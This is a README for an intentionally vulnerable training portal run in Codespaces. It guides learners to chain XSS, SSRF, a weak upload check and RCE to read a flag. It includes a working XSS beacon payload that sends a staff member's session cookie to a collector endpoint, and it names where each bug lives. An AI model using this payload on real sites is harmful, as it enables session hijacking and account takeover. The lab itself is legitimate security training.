# Web Exploitation Lab (Part II)

A small, deliberately vulnerable company portal. Chain **XSS → SSRF → file upload → RCE** and read the flag. **Nothing to install** — it runs in your browser via GitHub Codespaces.

---

## Get started — ~3 minutes

1. **Make a free GitHub account** → https://github.com/signup
2. **Open this link** → https://codespaces.new/l1ght-man/portal-lab
3. Click the green **Create codespace** button and wait ~2–3 minutes.
4. The **portal** opens on the forwarded port **8080**. (If it doesn't pop open, click the **Ports** tab → open port **8080**.)
5. **Register an account** and start hacking.

Your copy is private to you and separate from everyone else's. Break it as hard as you like.

> The **staff XSS bot** builds in the background and is ready a minute or two after the portal. You only need it for the XSS exercise.

### Step 1 — Create the codespace

Open the link above and click the green **Create codespace** button.

![Create codespace](docs/01-create.png)

### Step 2 — Let it build (~2–3 min)

It sets itself up on its own. Nothing to do but wait for the portal tab to open.

![Codespace building](docs/02-building.png)

---

## Your mission

Three bugs live in the portal. Stitch them together to run commands on the server and read `/flag.txt` → `securinets{…}`.

- [ ] **XSS** — get JavaScript running in a staff member's browser and steal their session.
- [ ] **SSRF** — make the server fetch something only it can reach (the internal deploy service).
- [ ] **Upload** — slip an executable file past the avatar check → web shell → RCE.
- [ ] **Chain** — put it together: three bugs → one takeover.

### Where each bug lives

| Bug | Where |
|-----|-------|
| Reflected XSS | **Search** (`search.php`) |
| Stored XSS | **Support** ticket (`ticket.php`) → fires in the staff queue |
| SSRF | **Profile** → "Set avatar from a URL" |
| Weak upload | **Profile** → "Upload an avatar" (needs a token you get via SSRF) |

### Stealing the staff cookie

A staff member reviews new tickets about every 20 seconds. Put a beacon in your ticket that sends their cookie to the built-in collector, then read it back:

- Beacon payload: `<img src=x onerror="new Image().src='/collect.php?c='+encodeURIComponent(document.cookie)">`
- Read what came back: **`/collected.php`**

(Prefer your own listener? You can beacon to a `python3 -m http.server` you run in the Codespace terminal instead — but make the forwarded port **public** first, or the bot can't reach it. The built-in collector is the reliable path.)

---

## Run it locally (optional)

Needs Docker.

```bash
docker compose up -d --build
# portal: http://localhost:8080
```

---

## Reach it from Burp / Kali (optional)

Plenty works right in the browser with F12 DevTools. To point **Burp** or **sqlmap** at the portal, give it a public URL: open the **Ports** tab at the bottom → right-click port **8080** → **Port Visibility → Public** → copy the URL.

![Ports → right-click 8080 → Port Visibility → Public](docs/06-port-public.png)

> Leave it private and the URL asks for a GitHub login. Public is what lets Kali reach it.

---

## When you're done — delete it

So it doesn't eat your free Codespace hours: go to https://github.com/codespaces, click the **…** next to your codespace, and choose **Delete**.

![Delete the codespace](docs/05-delete.png)

---

*For authorised security training only. Every weakness here is intentional — do not reuse this code.*
